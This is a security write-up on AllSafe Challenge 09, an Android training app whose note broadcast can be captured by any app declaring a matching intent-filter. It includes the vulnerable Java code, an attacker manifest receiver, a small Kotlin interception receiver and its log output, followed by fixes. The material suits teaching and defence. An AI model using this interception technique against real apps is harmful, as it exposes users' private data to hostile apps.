# Breaking Insecure Broadcast Receiver — A Permission Re-Delegation Bug Hiding Behind “Explicit”…

- **Source URL:** https://medium.com/@eddi.mboya/breaking-insecure-broadcast-receiver-a-permission-re-delegation-bug-hiding-behind-explicit-1d4d9f8fba51
- **Fetched from:** https://medium.com/feed/@eddi.mboya
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15048 (id 15048)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### **Breaking Insecure Broadcast Receiver — A Permission Re-Delegation Bug Hiding Behind “Explicit” Intents**

If you’ve spent any time in Android security, you know the mantra: *use explicit intents, not implicit ones, for anything sensitive*. AllSafe’s Challenge 09 is a sharp lesson in why that advice isn’t a checkbox — it’s about *where the component name comes from*, not just whether setComponent() gets called.

**The feature**

AllSafe has a note-taking challenge. Type a note, hit Save, and under the hood it broadcasts the note content to be “processed”:

Intent intent = new Intent();

intent.setAction("infosecadventures.allsafe.action.PROCESS\_NOTE");

intent.putExtra("server", "prod.allsafe.infosecadventures.io");

intent.putExtra("note", note.getText().toString());

intent.putExtra("notification\_message", "Allsafe is processing your note...");

PackageManager packageManager = requireActivity().getPackageManager();

List\<ResolveInfo> resolveInfos = packageManager.queryBroadcastReceivers(intent, 0);

for (ResolveInfo info : resolveInfos) {

ComponentName cn = new ComponentName(info.activityInfo.packageName, info.activityInfo.name);

intent.setComponent(cn);

requireActivity().sendBroadcast(intent);

}

At a glance this looks careful — it’s converting an implicit intent to an explicit one before sending. That’s the textbook fix for intent hijacking… except for one detail: **where does cn come from?**

**The actual bug**

queryBroadcastReceivers() resolves the implicit intent against every component on the device — across every installed app — that declares a matching \<intent-filter>. It doesn't care who you are. If I install an app with:

\<receiver android:name=".NoteInterceptReceiver" android:exported="true">

\<intent-filter>

\<action android:name="infosecadventures.allsafe.action.PROCESS\_NOTE" />

\</intent-filter>

\</receiver>

…my receiver shows up in that resolveInfos list, right alongside whatever AllSafe actually intended to reach. The loop then happily builds an explicit intent targeting *my* component and sends it the note content, server hostname, and notification string — no permission check, no setPackage(), nothing.

This is the “permission re-delegation”: AllSafe re-delegates trust to whoever shows up in an untrusted enumeration, under the false confidence that “it’s explicit now, so it’s safe.”

**Building the PoC**

A minimal receiver app proves it:

```
class NoteInterceptReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        Log.e("INTERCEPT", "note=${intent.getStringExtra("note")}")
        Log.e("INTERCEPT", "server=${intent.getStringExtra("server")}")
    }
}
```
Install it alongside AllSafe, type a note, hit Save:

E/INTERCEPT: Captured broadcast: action=infosecadventures.allsafe.action.PROCESS\_NOTE

E/INTERCEPT: note=building an app was some process

E/INTERCEPT: server=prod.allsafe.infosecadventures.io

E/INTERCEPT: notification\_message=Allsafe is processing your note...

Full interception, confirmed.

**A dead end worth mentioning**

My first instinct was to skip building an app entirely and just use Drozer’s app.broadcast.sniff, which registers a receiver dynamically at runtime. It produced nothing. The reason is instructive: queryBroadcastReceivers() only sees **statically declared, manifest-registered** receivers — dynamic ones registered via registerReceiver() in code are invisible to it. So this specific vulnerability can only be exploited by a real installed app with a manifest entry, not a transient tool. That's a meaningful distinction when you're scoping real-world risk.

**The fix**

- If the destination is known, address it directly — never derive it from queryBroadcastReceivers().
- Scope sends with intent.setPackage(context.getPackageName()) if it's meant to stay internal.
- If cross-app delivery is genuinely needed, guard it with a signature-level custom permission.
- Don’t put sensitive data in broadcast extras once you’re using implicit resolution — treat it as leaving the trust boundary.

**Takeaway**

“Explicit intent” is only as trustworthy as the thing that determined the component name. If that determination itself trusts attacker-influenceable input — like every manifest on the device — you haven’t fixed anything, you’ve just added a false sense of security.
